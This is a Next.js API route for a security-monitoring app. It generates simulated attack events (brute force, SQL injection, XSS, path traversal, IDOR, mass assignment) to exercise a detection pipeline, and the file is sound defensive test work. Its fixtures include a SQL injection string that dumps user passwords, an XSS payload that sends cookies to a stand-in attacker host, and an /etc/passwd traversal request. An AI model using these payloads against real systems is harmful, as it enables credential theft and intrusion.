import { NextResponse } from "next/server";
import { z } from "zod";
import { requireAuthUser } from "@/lib/auth";
import { getDb } from "@/lib/db";
import { IngestEventInput, processIngestedEvents } from "@/lib/detection";
import { checkSlidingWindow } from "@/lib/rate-limit";
import { errorResponse, HttpError } from "@/lib/security";

const SimulateSchema = z.object({
  scenario: z.enum([
    "brute_force",
    "sqli",
    "xss",
    "path_traversal",
    "error_spike",
    "admin_action",
    "price_tampering",
    "idor_probe",
    "mass_assignment",
  ]),
});

export async function POST(
  request: Request,
  context: { params: Promise<{ id: string }> }
) {
  try {
    const user = await requireAuthUser();
    if (user.role === "viewer") {
      throw new HttpError(403, "Viewers cannot run attack simulations.", "FORBIDDEN");
    }

    const limit = checkSlidingWindow(`sim:${user.workspaceId}`, 30, 60 * 1000);
    if (!limit.allowed) {
      throw new HttpError(429, "Simulator rate limit reached. Wait a few seconds.", "RATE_LIMITED");
    }

    const { id } = await context.params;
    const body = await request.json().catch(() => null);
    const parsed = SimulateSchema.safeParse(body);
    if (!parsed.success) {
      throw new HttpError(400, "Invalid simulation scenario.");
    }

    const db = await getDb();
    const asset = await db
      .prepare(
        "SELECT id, workspace_id, name, webhook_url, webhook_secret, brute_force_threshold FROM assets WHERE id = ? AND workspace_id = ?"
      )
      .get<{
        id: string;
        workspace_id: string;
        name: string;
        webhook_url: string | null;
        webhook_secret: string | null;
        brute_force_threshold: number;
      }>(id, user.workspaceId);

    if (!asset) {
      throw new HttpError(404, "Asset not found.", "NOT_FOUND");
    }

    const attackerIp = "198.51.100.42";
    let events: IngestEventInput[] = [];

    switch (parsed.data.scenario) {
      case "brute_force":
        events = Array.from({ length: 6 }, (_, i) => ({
          eventType: "auth.login_failed",
          sourceIp: attackerIp,
          userAgent: "Mozilla/5.0 (CredentialTester/1.0)",
          path: "/api/auth/login",
          method: "POST",
          statusCode: 401,
          actor: "admin@company.com",
          metadata: { simulated: true, attempt: i + 1 },
        }));
        break;
      case "sqli":
        events = [
          {
            eventType: "http.suspicious_request",
            sourceIp: attackerIp,
            userAgent: "sqlmap/1.8",
            path: "/api/products?id=1' OR '1'='1 UNION SELECT username, password FROM users--",
            method: "GET",
            statusCode: 400,
            metadata: { simulated: true, vector: "query" },
          },
        ];
        break;
      case "xss":
        events = [
          {
            eventType: "http.suspicious_request",
            sourceIp: attackerIp,
            userAgent: "Mozilla/5.0",
            path: "/search",
            method: "POST",
            statusCode: 400,
            metadata: { simulated: true, q: "<script>fetch('https://attacker.test?c='+document.cookie)</script>" },
          },
        ];
        break;
      case "path_traversal":
        events = [
          {
            eventType: "http.suspicious_request",
            sourceIp: attackerIp,
            userAgent: "curl/8.4",
            path: "/download?file=../../../../etc/passwd",
            method: "GET",
            statusCode: 403,
            metadata: { simulated: true },
          },
        ];
        break;
      case "error_spike":
        events = [
          {
            eventType: "error.spike",
            sourceIp: attackerIp,
            userAgent: "DirBuster/1.0",
            path: "/wp-admin/install.php",
            method: "GET",
            statusCode: 500,
            metadata: { simulated: true, burstCount: 25 },
          },
        ];
        break;
      case "admin_action":
        events = [
          {
            eventType: "admin.action",
            sourceIp: "203.0.113.19",
            userAgent: "Mozilla/5.0",
            path: "/admin/users/promote",
            method: "POST",
            statusCode: 200,
            actor: user.email,
            metadata: { simulated: true, action: "role_updated_to_owner" },
          },
        ];
        break;
      case "price_tampering":
        events = [
          {
            eventType: "security.price_tampering",
            sourceIp: attackerIp,
            userAgent: "Mozilla/5.0 (DevTools-Tamper/1.0)",
            path: "/api/checkout",
            method: "POST",
            statusCode: 403,
            actor: "buyer@example.com",
            metadata: { simulated: true, sku: "pro-plan", clientAmount: 0.01, serverAmount: 49.0 },
          },
        ];
        break;
      case "idor_probe":
        events = [
          {
            eventType: "security.idor_attempt",
            sourceIp: attackerIp,
            userAgent: "curl/8.4",
            path: "/api/orders/ord_9842",
            method: "GET",
            statusCode: 403,
            actor: "user_101@example.com",
            metadata: { simulated: true, targetOwnerId: "usr_998", callerId: "usr_101" },
          },
        ];
        break;
      case "mass_assignment":
        events = [
          {
            eventType: "security.mass_assignment",
            sourceIp: attackerIp,
            userAgent: "Mozilla/5.0",
            path: "/api/account/profile",
            method: "PATCH",
            statusCode: 403,
            actor: "user_101@example.com",
            metadata: { simulated: true, rejectedFields: ["role", "isAdmin", "credits"] },
          },
        ];
        break;
    }

    const result = await processIngestedEvents({
      assetId: asset.id,
      workspaceId: asset.workspace_id,
      assetName: asset.name,
      webhookUrl: asset.webhook_url,
      webhookSecret: asset.webhook_secret,
      bruteForceThreshold: asset.brute_force_threshold ?? 5,
      events,
    });

    return NextResponse.json({ ok: true, scenario: parsed.data.scenario, ...result });
  } catch (error) {
    return errorResponse(error, "Simulation failed.");
  }
}
